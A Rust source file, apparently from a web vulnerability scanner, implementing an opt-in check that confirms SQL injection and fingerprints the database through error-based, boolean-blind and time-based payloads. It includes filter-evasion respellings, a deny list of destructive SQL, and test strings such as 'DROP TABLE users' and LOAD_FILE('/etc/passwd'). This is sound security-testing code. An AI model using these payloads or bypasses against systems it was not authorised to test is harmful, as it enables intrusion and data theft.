//! SQL injection fingerprint (WP-83). Exploitation stops at proof.
//!
//! Owner's decision: once an injection is found, this check confirms it and fingerprints the database, and does
//! nothing else. It reads exactly three values, the version of the DBMS, the current database name and the current
//! user, from a fixed list of expressions ([`Dbms::version`], [`Dbms::database`], [`Dbms::user`]). It never reads a
//! table, a row, a credential or a file, never sends a stacked statement (no `;`), a `UNION`, a comment or a write,
//! and never runs a command. [`safe`] checks every payload against that before it is sent; one that fails is not
//! sent and ends the check for the insertion point.
//!
//! Three techniques, tried in order (the first that proves the injection wins):
//! - error based: the three values come back inside a database error message (MySQL, PostgreSQL, SQL Server);
//! - boolean blind: an always-true and an always-false condition give two different pages (twice), a condition that
//!   only one DBMS can evaluate names it, and each value is read one character at a time by comparisons (at most
//!   [`MAX_VERSION`] and [`MAX_NAME`] characters), through the same two pages (MySQL, PostgreSQL, SQL Server, SQLite);
//! - time based: a delay only one DBMS has delays the answer and a delay of zero does not (MySQL, PostgreSQL, SQL
//!   Server); this names the DBMS and nothing else. SQL Server has no delay inside an expression: its `WAITFOR DELAY
//!   '0:0:N'` is a statement of its own, which T-SQL accepts after the original one without a `;`. That one fixed
//!   form is the only statement [`safe`] lets through besides the original query: a delay of at most [`DELAY_SECS`]
//!   seconds, nothing after it, never combined with anything else, and it reads nothing.
//!
//! The check is intrusive, so it is off unless named ([`crate::OPT_IN`]) and refuses a target the user has not
//! confirmed ([`crate::Options::fingerprint_confirmed`]). Every request goes through [`Shared::send`], so the scope
//! gate, its rate limit, the scan's request cap and delay apply, and the check adds a pause of its own (`PACE`)
//! before each probe.

use std::time::Duration;

use crate::checks::{self, DELAY_SECS, Hit};
use crate::{Answer, Confidence, Point, Req, Severity, Shared};

pub const SQLI_FINGERPRINT: &str = "active-sqli-fingerprint";

/// The pause before each probe, on top of the scan's delay and the gate's rate limit.
const PACE: Duration = Duration::from_millis(15);
/// The most characters read of a version string and of a name.
const MAX_VERSION: usize = 24;
const MAX_NAME: usize = 32;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Dbms {
    MySql,
    Postgres,
    Mssql,
    Sqlite,
    Oracle,
}

const ALL: [Dbms; 5] = [
    Dbms::MySql,
    Dbms::Postgres,
    Dbms::Mssql,
    Dbms::Sqlite,
    Dbms::Oracle,
];

impl Dbms {
    fn name(self) -> &'static str {
        match self {
            Self::MySql => "MySQL or MariaDB",
            Self::Postgres => "PostgreSQL",
            Self::Mssql => "Microsoft SQL Server",
            Self::Sqlite => "SQLite",
            Self::Oracle => "Oracle Database",
        }
    }

    // The only expressions this check ever asks a database to evaluate (besides constants and sleeps).
    fn version(self) -> &'static str {
        match self {
            Self::MySql | Self::Postgres => "VERSION()",
            Self::Mssql => "@@VERSION",
            Self::Sqlite => "SQLITE_VERSION()",
            // Oracle has no version function: this one read of the banner is the single `FROM` besides the
            // PostgreSQL sleep that [`safe`] allows.
            Self::Oracle => ORACLE_BANNER,
        }
    }

    fn database(self) -> Option<&'static str> {
        match self {
            Self::MySql => Some("DATABASE()"),
            Self::Postgres => Some("CURRENT_DATABASE()"),
            Self::Mssql => Some("DB_NAME()"),
            Self::Oracle => Some("SYS_CONTEXT('USERENV','DB_NAME')"),
            Self::Sqlite => None,
        }
    }

    fn user(self) -> Option<&'static str> {
        match self {
            Self::MySql => Some("CURRENT_USER()"),
            Self::Postgres => Some("CURRENT_USER"),
            Self::Mssql => Some("SYSTEM_USER"),
            Self::Oracle => Some("USER"),
            Self::Sqlite => None,
        }
    }

    /// A condition that is true on this DBMS and an error (so, not true) on the others.
    fn probe(self) -> &'static str {
        match self {
            Self::MySql => "CONNECTION_ID()>0",
            Self::Postgres => "PG_BACKEND_PID()>0",
            Self::Mssql => "@@SPID>0",
            Self::Sqlite => "LENGTH(SQLITE_VERSION())>0",
            Self::Oracle => "ROWNUM>0",
        }
    }

    /// A condition whose evaluation fails with an error message that quotes `expr` (prefixed with `marker` where
    /// the DBMS allows a text prefix). SQLite has no such error.
    fn error_cond(self, marker: &str, expr: &str) -> Option<String> {
        match self {
            Self::MySql => Some(format!("EXTRACTVALUE(1,CONCAT(0x7e,({expr})))")),
            Self::Postgres => Some(format!("1=CAST(('{marker}'||({expr})) AS INT)")),
            Self::Mssql => Some(format!("1=CONVERT(INT,('{marker}'+({expr})))")),
            Self::Sqlite | Self::Oracle => None,
        }
    }

    /// The numeric code of the character of `expr` at `pos` (1 based); null (so not greater than anything) past the end.
    fn char_code(self, expr: &str, pos: usize) -> String {
        match self {
            Self::MySql | Self::Mssql => format!("ASCII(SUBSTRING(({expr}),{pos},1))"),
            Self::Postgres | Self::Oracle => format!("ASCII(SUBSTR(({expr}),{pos},1))"),
            Self::Sqlite => format!("UNICODE(SUBSTR(({expr}),{pos},1))"),
        }
    }

    /// A condition that makes the server sleep `secs` seconds. SQL Server has none inside an expression (see
    /// [`Dbms::delay_payload`]).
    fn sleep_cond(self, secs: u64) -> Option<String> {
        match self {
            Self::MySql => Some(format!("SLEEP({secs})")),
            Self::Postgres => Some(format!("1=(SELECT 1 FROM PG_SLEEP({secs}))")),
            Self::Mssql | Self::Sqlite | Self::Oracle => None,
        }
    }

    /// The whole payload that makes the server wait `secs` seconds, or `None` when this DBMS has no way. SQL Server's
    /// `WAITFOR DELAY` follows the original statement (no `;`, no comment: the query's own closing quote ends the
    /// time literal in a quoted value).
    fn delay_payload(self, ctx: Ctx, orig: &str, secs: u64) -> Option<String> {
        if self == Self::Mssql {
            let stmt = ctx.tamper.apply(&format!(" WAITFOR DELAY '0:0:{secs}"));
            return Some(if ctx.quoted {
                format!("{orig}'{stmt}")
            } else {
                format!("{orig}{stmt}'")
            });
        }
        self.sleep_cond(secs).map(|c| ctx.wrap(orig, &c))
    }
}

/// Oracle's version banner: the one system view this check reads, one row.
const ORACLE_BANNER: &str = "SELECT BANNER FROM V$VERSION WHERE ROWNUM=1";

/// How the probes are spelled to get past a filter that matches the plain form. A transform changes spelling only:
/// the statement means the same, so it stays inside what [`safe`] checks (which looks at the plain meaning:
/// case-folded, whitespace folded to spaces). Text inside quotes is never changed.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Tamper {
    /// As written.
    Plain,
    /// `AnD`, `sElEcT`: a filter that matches `AND` or `and` only.
    MixedCase,
    /// A tab for every space: a filter that looks for spaces.
    Tab,
    /// `ANANDD`: a filter that strips `AND` once.
    Doubled,
}

impl Tamper {
    const FILTER_BYPASSES: [Tamper; 3] = [Tamper::MixedCase, Tamper::Tab, Tamper::Doubled];

    fn name(self) -> &'static str {
        match self {
            Self::Plain => "plain",
            Self::MixedCase => "mixed-case keywords",
            Self::Tab => "tabs for spaces",
            Self::Doubled => "doubled AND",
        }
    }

    fn apply(self, s: &str) -> String {
        if self == Self::Plain {
            return s.to_string();
        }
        let mut out = String::with_capacity(s.len() + 8);
        let (mut quoted, mut word) = (false, String::new());
        let flush = |w: &mut String, out: &mut String| {
            // A word that starts with a digit (`0x7e`, `1e5`) is a number: left alone.
            let numeric = w.chars().next().is_some_and(|c| c.is_ascii_digit());
            match self {
                Self::MixedCase if !numeric => {
                    out.extend(w.chars().enumerate().map(|(i, c)| {
                        if i % 2 == 0 {
                            c.to_ascii_uppercase()
                        } else {
                            c.to_ascii_lowercase()
                        }
                    }));
                }
                Self::Doubled if w.eq_ignore_ascii_case("and") => out.push_str("ANANDD"),
                _ => out.push_str(w),
            }
            w.clear();
        };
        for c in s.chars() {
            if quoted {
                out.push(c);
                quoted = c != '\'';
            } else if c == '\'' {
                flush(&mut word, &mut out);
                out.push(c);
                quoted = true;
            } else if c.is_ascii_alphanumeric() || matches!(c, '_' | '$' | '@') {
                word.push(c);
            } else {
                flush(&mut word, &mut out);
                out.push(if c == ' ' && self == Self::Tab { '\t' } else { c });
            }
        }
        flush(&mut word, &mut out);
        out
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
struct Ctx {
    /// The value sits in quotes in the query (`WHERE id = '1' AND ...`), otherwise it is a number (`WHERE id = 1 AND ...`).
    quoted: bool,
    tamper: Tamper,
}

impl Ctx {
    const fn new(quoted: bool, tamper: Tamper) -> Self {
        Self { quoted, tamper }
    }

    /// `orig` with the condition `cond` added, so that the rest of the query stays valid. No comment, no `;`.
    fn wrap(self, orig: &str, cond: &str) -> String {
        let (and, cond) = (self.tamper.apply(" AND "), self.tamper.apply(cond));
        if self.quoted {
            format!("{orig}'{and}{cond}{and}'1'='1")
        } else {
            format!("{orig}{and}{cond}")
        }
    }
}

/// Why the check ended without a verdict: the scan was stopped, a limit was reached, the gate refused, or a payload
/// failed [`safe`].
#[derive(Debug)]
struct Stop;

/// What was proven.
struct Fp {
    technique: &'static str,
    tamper: Tamper,
    dbms: Option<Dbms>,
    version: Option<String>,
    database: Option<String>,
    user: Option<String>,
    payload: String,
    flow_id: i64,
    certain: bool,
}

/// Whether a payload stays inside what this check promises: no stacked statement, comment, `UNION`, write, file or
/// command, no schema or system tables, and only the one `FROM` the PostgreSQL sleep or Oracle's version banner needs. Checked on every payload
/// before it is sent.
pub(crate) fn safe(payload: &str) -> bool {
    let low = payload.to_ascii_lowercase().replace(['\t', '\n', '\r'], " ");
    const NEVER: &[&str] = &[
        ";",
        "--",
        "/*",
        "#",
        "union",
        "insert",
        "update",
        "delete",
        "drop",
        "alter",
        "create",
        "truncate",
        "exec",
        "xp_",
        "outfile",
        "dumpfile",
        "load_file",
        "load data",
        "copy ",
        "information_schema",
        "pg_catalog",
        "pg_read",
        "sys.",
        "sysobjects",
        "mysql.",
        "sqlite_master",
        "into ",
        "password",
        "passwd",
        "shadow",
        "pg_shadow",
        "attach",
        "pragma",
        "xp_cmdshell",
        "openrowset",
        "lo_import",
        "utl_",
        "dbms_",
    ];
    if NEVER.iter().any(|w| low.contains(w)) {
        return false;
    }
    // The one statement allowed after the original query: `WAITFOR DELAY '0:0:N'` with N a second count up to
    // DELAY_SECS, once, and nothing after it.
    if let Some(i) = low.find("waitfor") {
        let Some(rest) = low[i + "waitfor".len()..].strip_prefix(" delay '0:0:") else {
            return false;
        };
        let n = rest.strip_suffix('\'').unwrap_or(rest);
        if low.matches("waitfor").count() != 1
            || n.is_empty()
            || n.len() > 2
            || !n.bytes().all(|b| b.is_ascii_digit())
            || n.parse::<u64>().is_ok_and(|n| n > DELAY_SECS)
        {
            return false;
        }
    }
    let froms = low.matches(" from ").count();
    froms == 0
        || (froms == 1 && (low.contains("from pg_sleep(") || low.contains("from v$version where rownum=1)")))
}

/// A confirmed target is written `host:port`.
pub(crate) fn valid_target(t: &str) -> bool {
    t.rsplit_once(':').is_some_and(|(h, p)| {
        !h.is_empty()
            && h.chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '_' | ':' | '[' | ']'))
            && p.parse::<u16>().is_ok()
    })
}

/// Probe, pace and read one answer. Never sends a payload that is not [`safe`].
async fn go(sh: &Shared, req: &Req, point: &Point, payload: &str) -> Result<Answer, Stop> {
    if !safe(payload) {
        return Err(Stop);
    }
    tokio::time::sleep(PACE).await;
    sh.send(req, req.bytes(Some((point, payload)))).await.ok_or(Stop)
}

fn same(a: &Answer, b: &Answer) -> bool {
    a.status == b.status && a.body == b.body
}

pub(crate) async fn run(sh: &Shared, req: &Req, point: &Point) {
    let key = format!("{}:{}", req.host.to_ascii_lowercase(), req.port);
    if !sh
        .opts
        .fingerprint_confirmed
        .iter()
        .any(|c| c.eq_ignore_ascii_case(&key))
    {
        sh.unconfirmed
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner)
            .insert(key);
        return;
    }
    let Ok(Some(fp)) = prove(sh, req, point).await else {
        return;
    };
    let part = |label: &str, v: &Option<String>| v.as_ref().map(|v| format!(" {label}: {v}."));
    let mut found = format!(
        "In {} the injection was confirmed by a {} technique and the database identified as {}.",
        req.label(point),
        fp.technique,
        fp.dbms
            .map_or("unknown (no known DBMS answered its probe)", Dbms::name),
    );
    for p in [
        part("Version", &fp.version),
        part("Current database", &fp.database),
        part("Current user", &fp.user),
    ]
    .into_iter()
    .flatten()
    {
        found.push_str(&p);
    }
    if fp.tamper != Tamper::Plain {
        found.push_str(&format!(
            " A filter turned the plain probes away; the probes were respelled ({}), which changes their spelling only.",
            fp.tamper.name()
        ));
    }
    found.push_str(
        " Exploitation stops here by design: no table, row, credential or file was read and no stacked or \
         destructive statement was sent.",
    );
    checks::report(
        sh,
        req,
        point,
        fp.flow_id,
        Hit {
            check: SQLI_FINGERPRINT,
            title: "SQL injection confirmed and fingerprinted (proof only)",
            severity: Severity::High,
            confidence: if fp.certain {
                Confidence::Certain
            } else {
                Confidence::Firm
            },
            payload: fp.payload,
            detail: found,
            remediation: "Use parameterised queries; never build SQL from request data. Run the application's \
                          database account with the least rights it needs, and keep database errors out of \
                          responses.",
            cwe: 89,
        },
    );
}

async fn prove(sh: &Shared, req: &Req, point: &Point) -> Result<Option<Fp>, Stop> {
    let orig = match req.value(point) {
        v if v.is_empty() => "1".to_string(),
        v => v,
    };
    if let Some(fp) = attempt(sh, req, point, &orig, Tamper::Plain).await? {
        return Ok(Some(fp));
    }
    // Only when an always-true condition did not get the page of the unchanged value (a filter's refusal, or a filter
    // that cuts the keyword out) are the probes respelled; a page that shrugs the condition off is left alone.
    if !rejected(sh, req, point, &orig).await? {
        return Ok(None);
    }
    for t in Tamper::FILTER_BYPASSES {
        if let Some(fp) = attempt(sh, req, point, &orig, t).await? {
            return Ok(Some(fp));
        }
    }
    Ok(None)
}

/// Whether a plain always-true condition got a different status or page from the unchanged value. A page that only
/// repeats the condition back is not a refusal.
async fn rejected(sh: &Shared, req: &Req, point: &Point, orig: &str) -> Result<bool, Stop> {
    let base = go(sh, req, point, orig).await?;
    let t = go(sh, req, point, &Ctx::new(false, Tamper::Plain).wrap(orig, "1=1")).await?;
    Ok(t.status != base.status || (!same(&base, &t) && !t.body.contains("1=1")))
}

/// The three techniques in order, spelled with `tamper`.
async fn attempt(
    sh: &Shared,
    req: &Req,
    point: &Point,
    orig: &str,
    tamper: Tamper,
) -> Result<Option<Fp>, Stop> {
    let ctxs = [Ctx::new(false, tamper), Ctx::new(true, tamper)];
    for ctx in ctxs {
        if let Some(fp) = by_error(sh, req, point, ctx, orig).await? {
            return Ok(Some(fp));
        }
    }
    for ctx in ctxs {
        if let Some(fp) = by_boolean(sh, req, point, ctx, orig).await? {
            return Ok(Some(fp));
        }
    }
    for ctx in ctxs {
        if let Some(fp) = by_time(sh, req, point, ctx, orig).await? {
            return Ok(Some(fp));
        }
    }
    Ok(None)
}

/// The text a database error shows for `expr`: after the marker (or the `~` MySQL's XPath error puts first).
fn read_error(d: Dbms, marker: &str, expr: &str, body: &str) -> Option<String> {
    let end = |c: char| matches!(c, '\'' | '"' | '<' | '&' | '\n' | '\r' | '\\');
    // A page that echoes the payload shows the expression's own text, not its value: that is not proof.
    let take = |rest: &str| {
        let v: String = rest.chars().take_while(|c| !end(*c)).take(120).collect();
        let v = v.trim();
        (!v.is_empty() && !v.to_ascii_uppercase().contains(&expr.to_ascii_uppercase())).then(|| v.to_string())
    };
    if d == Dbms::MySql {
        return body.match_indices("'~").find_map(|(i, _)| take(&body[i + 2..]));
    }
    // The page may repeat the marker inside the query it echoes (followed by a quote: empty); the first non-empty
    // text after a marker is the value.
    body.match_indices(marker)
        .find_map(|(i, _)| take(&body[i + marker.len()..]))
}

async fn by_error(sh: &Shared, req: &Req, point: &Point, ctx: Ctx, orig: &str) -> Result<Option<Fp>, Stop> {
    for d in ALL {
        let m = sh.marker();
        let Some(cond) = d.error_cond(&m, d.version()) else {
            continue;
        };
        let payload = ctx.wrap(orig, &cond);
        let a = go(sh, req, point, &payload).await?;
        let Some(version) = read_error(d, &m, d.version(), &a.body) else {
            continue;
        };
        let mut fp = Fp {
            technique: "error-based",
            tamper: ctx.tamper,
            dbms: Some(d),
            version: Some(version),
            database: None,
            user: None,
            payload,
            flow_id: a.flow_id,
            certain: true,
        };
        for (slot, expr) in [(0, d.database()), (1, d.user())] {
            let Some(expr) = expr else { continue };
            let m = sh.marker();
            let Some(cond) = d.error_cond(&m, expr) else {
                continue;
            };
            let a = go(sh, req, point, &ctx.wrap(orig, &cond)).await?;
            let v = read_error(d, &m, expr, &a.body);
            if slot == 0 {
                fp.database = v;
            } else {
                fp.user = v;
            }
        }
        return Ok(Some(fp));
    }
    Ok(None)
}

async fn by_boolean(sh: &Shared, req: &Req, point: &Point, ctx: Ctx, orig: &str) -> Result<Option<Fp>, Stop> {
    let base = go(sh, req, point, orig).await?;
    let t = go(sh, req, point, &ctx.wrap(orig, "1=1")).await?;
    if !same(&base, &t) {
        return Ok(None);
    }
    let f = go(sh, req, point, &ctx.wrap(orig, "1=2")).await?;
    if same(&t, &f) {
        return Ok(None);
    }
    // The same again with other constants, so a page that merely varies is not taken for a condition.
    let t2 = go(sh, req, point, &ctx.wrap(orig, "2=2")).await?;
    let f2 = go(sh, req, point, &ctx.wrap(orig, "2=3")).await?;
    if !same(&t, &t2) || !same(&f, &f2) {
        return Ok(None);
    }
    let mut fp = Fp {
        technique: "boolean-blind",
        tamper: ctx.tamper,
        dbms: None,
        version: None,
        database: None,
        user: None,
        payload: ctx.wrap(orig, "1=2"),
        flow_id: f.flow_id,
        certain: false,
    };
    for d in ALL {
        let p = ctx.wrap(orig, d.probe());
        let a = go(sh, req, point, &p).await?;
        if same(&a, &t) {
            fp.dbms = Some(d);
            fp.payload = p;
            fp.flow_id = a.flow_id;
            break;
        }
    }
    let Some(d) = fp.dbms else {
        return Ok(Some(fp));
    };
    let read = Blind {
        sh,
        req,
        point,
        ctx,
        orig,
        d,
        truth: &t,
    };
    fp.version = read.string(d.version(), MAX_VERSION).await?;
    if let Some(e) = d.database() {
        fp.database = read.string(e, MAX_NAME).await?;
    }
    if let Some(e) = d.user() {
        fp.user = read.string(e, MAX_NAME).await?;
    }
    Ok(Some(fp))
}

/// Reads one allowed expression through the two pages of a boolean-blind injection.
struct Blind<'a> {
    sh: &'a Shared,
    req: &'a Req,
    point: &'a Point,
    ctx: Ctx,
    orig: &'a str,
    d: Dbms,
    /// The page of a true condition.
    truth: &'a Answer,
}

impl Blind<'_> {
    async fn greater(&self, expr: &str, pos: usize, n: u32) -> Result<bool, Stop> {
        let cond = format!("{}>{n}", self.d.char_code(expr, pos));
        let a = go(self.sh, self.req, self.point, &self.ctx.wrap(self.orig, &cond)).await?;
        Ok(same(&a, self.truth))
    }

    /// Up to `max` characters of `expr`, by binary search on each character's code (printable ASCII; the first
    /// position that is empty ends it).
    async fn string(&self, expr: &str, max: usize) -> Result<Option<String>, Stop> {
        let mut out = String::new();
        for pos in 1..=max {
            if !self.greater(expr, pos, 31).await? {
                break;
            }
            let (mut lo, mut hi) = (31u32, 126u32);
            while hi - lo > 1 {
                let mid = (lo + hi) / 2;
                if self.greater(expr, pos, mid).await? {
                    lo = mid;
                } else {
                    hi = mid;
                }
            }
            out.push(char::from_u32(hi).unwrap_or('?'));
        }
        Ok((!out.is_empty()).then_some(out))
    }
}

async fn by_time(sh: &Shared, req: &Req, point: &Point, ctx: Ctx, orig: &str) -> Result<Option<Fp>, Stop> {
    if !checks::is_quick(sh, req, point, orig).await {
        return Ok(None);
    }
    for d in ALL {
        let (Some(slow), Some(fast)) = (
            d.delay_payload(ctx, orig, DELAY_SECS),
            d.delay_payload(ctx, orig, 0),
        ) else {
            continue;
        };
        if !safe(&slow) || !safe(&fast) {
            return Err(Stop);
        }
        let proof = checks::timed(sh, req, point, &slow, &fast).await.ok_or(Stop)?;
        if let Some(a) = proof {
            return Ok(Some(Fp {
                technique: "time-based",
                tamper: ctx.tamper,
                dbms: Some(d),
                version: None,
                database: None,
                user: None,
                payload: slow,
                flow_id: a.flow_id,
                certain: false,
            }));
        }
    }
    Ok(None)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn every_payload_is_safe() {
        for d in ALL {
            for ctx in [false, true].into_iter().flat_map(|q| {
                [Tamper::Plain, Tamper::MixedCase, Tamper::Tab, Tamper::Doubled]
                    .into_iter()
                    .map(move |t| Ctx::new(q, t))
            }) {
                let mut conds = vec![d.probe().to_string(), "1=1".into(), "1=2".into()];
                for e in [Some(d.version()), d.database(), d.user()].into_iter().flatten() {
                    conds.push(d.char_code(e, 3));
                    conds.extend(d.error_cond("bsn0123456789", e));
                }
                let mut payloads: Vec<String> = conds.iter().map(|c| ctx.wrap("1", c)).collect();
                for secs in [0, DELAY_SECS] {
                    payloads.extend(d.delay_payload(ctx, "1", secs));
                }
                for p in payloads {
                    assert!(safe(&p), "{d:?} {ctx:?}: {p}");
                }
            }
        }
    }

    #[test]
    fn what_is_not_proof_is_refused() {
        for bad in [
            "1; DROP TABLE users",
            "1 UNION SELECT password FROM users",
            "1 AND 1=1-- -",
            "1 AND (SELECT password FROM users LIMIT 1)='a'",
            "1 AND (SELECT table_name FROM information_schema.tables)",
            "1;WAITFOR DELAY '0:0:2'",
            // A delay is allowed in its one fixed form only.
            "1 WAITFOR DELAY '0:0:2'; DROP TABLE t",
            "1 WAITFOR DELAY '0:0:2' SELECT 1",
            "1 WAITFOR DELAY '0:0:9'",
            "1 WAITFOR DELAY '0:0:2' WAITFOR DELAY '0:0:2'",
            "1 WAITFOR TIME '23:00'",
            "1 WAITFOR DELAY '0:0:x'",
            "1 WAITFOR DELAY '0:0:",
            "1\tWaItFoR\tDELAY\t'0:0:2' AND 1=1-- -",
            "1 AND LOAD_FILE('/etc/passwd')",
            "1 AND 1=1 /* x */",
            "1 AND (SELECT 1 FROM PG_SLEEP(2)) AND (SELECT 1 FROM t)",
            "1 AND (SELECT 1 FROM V$VERSION WHERE ROWNUM=1) AND (SELECT 1 FROM t)",
            "1 AND (SELECT banner FROM v$version)>1",
            // Respelled with tabs or newlines, the meaning is the same and so is the verdict.
            "1\tUNION\tSELECT\tpassword\tFROM\tusers",
            "1\nAND\n(SELECT\tpassword\tFROM\tusers\tLIMIT\t1)='a'",
            "1 aNd (sElEcT 1 fRoM t)",
        ] {
            assert!(!safe(bad), "{bad}");
        }
    }

    #[test]
    fn the_sql_server_delay_is_one_fixed_statement() {
        for (quoted, tamper, secs, want) in [
            (false, Tamper::Plain, 2, "1 WAITFOR DELAY '0:0:2'"),
            (true, Tamper::Plain, 0, "1' WAITFOR DELAY '0:0:0"),
            (false, Tamper::Tab, 2, "1\tWAITFOR\tDELAY\t'0:0:2'"),
            (true, Tamper::MixedCase, 2, "1' WaItFoR DeLaY '0:0:2"),
        ] {
            let p = Dbms::Mssql
                .delay_payload(Ctx::new(quoted, tamper), "1", secs)
                .unwrap();
            assert_eq!(p, want);
            assert!(safe(&p), "{p}");
        }
        for d in [Dbms::Sqlite, Dbms::Oracle] {
            assert_eq!(d.delay_payload(Ctx::new(false, Tamper::Plain), "1", 2), None);
        }
    }

    #[test]
    fn targets_are_host_and_port() {
        assert!(valid_target("shop.example:443"));
        assert!(valid_target("127.0.0.1:8080"));
        assert!(!valid_target("shop.example"));
        assert!(!valid_target("https://shop.example:443"));
        assert!(!valid_target(":80"));
        assert!(!valid_target("a b:80"));
    }

    #[test]
    fn error_text_is_read_after_the_marker_not_from_an_echo() {
        let body = "ERROR: x '' bsn1||(VERSION()) ... invalid input syntax for type integer: \"bsn1PostgreSQL 15.4\"";
        assert_eq!(
            read_error(Dbms::Postgres, "bsn1", "VERSION()", body).as_deref(),
            Some("PostgreSQL 15.4")
        );
        assert_eq!(
            read_error(Dbms::MySql, "", "VERSION()", "XPATH syntax error: '~8.0.36'").as_deref(),
            Some("8.0.36")
        );
        // A page that repeats the payload, HTML-escaped or not, is not an answer.
        let echo = "bsn1&#39;||(VERSION())) AS INT)";
        assert_eq!(read_error(Dbms::Postgres, "bsn1", "VERSION()", echo), None);
        assert_eq!(
            read_error(Dbms::Postgres, "bsn1", "VERSION()", "bsn1 ||(VERSION())"),
            None
        );
        assert_eq!(read_error(Dbms::Mssql, "bsn1", "@@VERSION", "nothing here"), None);
    }

    #[test]
    fn respelling_changes_the_spelling_and_nothing_else() {
        assert_eq!(Tamper::Plain.apply("1 AND 2=2"), "1 AND 2=2");
        assert_eq!(Tamper::MixedCase.apply(" AND LENGTH(X)>0"), " AnD LeNgTh(X)>0");
        assert_eq!(Tamper::Tab.apply(" AND 1=1 "), "\tAND\t1=1\t");
        assert_eq!(Tamper::Doubled.apply(" AND 1=1"), " ANANDD 1=1");
        // Quotes and numbers are left alone, so a marker still comes back as sent and `0x7e` stays hex.
        let c = "EXTRACTVALUE(1,CONCAT(0x7e,(VERSION())))";
        assert_eq!(
            Tamper::MixedCase.apply(c),
            "ExTrAcTvAlUe(1,CoNcAt(0x7e,(VeRsIoN())))"
        );
        assert_eq!(
            Tamper::MixedCase.apply("1=CAST(('bsn123'||(X)) AS INT)"),
            "1=CaSt(('bsn123'||(X)) As InT)"
        );
        assert_eq!(Tamper::Tab.apply("a 'x y' b"), "a\t'x y'\tb");
        // The wrapper respells its own AND, never the page's original value.
        assert_eq!(
            Ctx::new(true, Tamper::Doubled).wrap("1", "1=1"),
            "1' ANANDD 1=1 ANANDD '1'='1"
        );
        assert_eq!(Ctx::new(false, Tamper::Tab).wrap("a b", "1=1"), "a b\tAND\t1=1");
    }
}
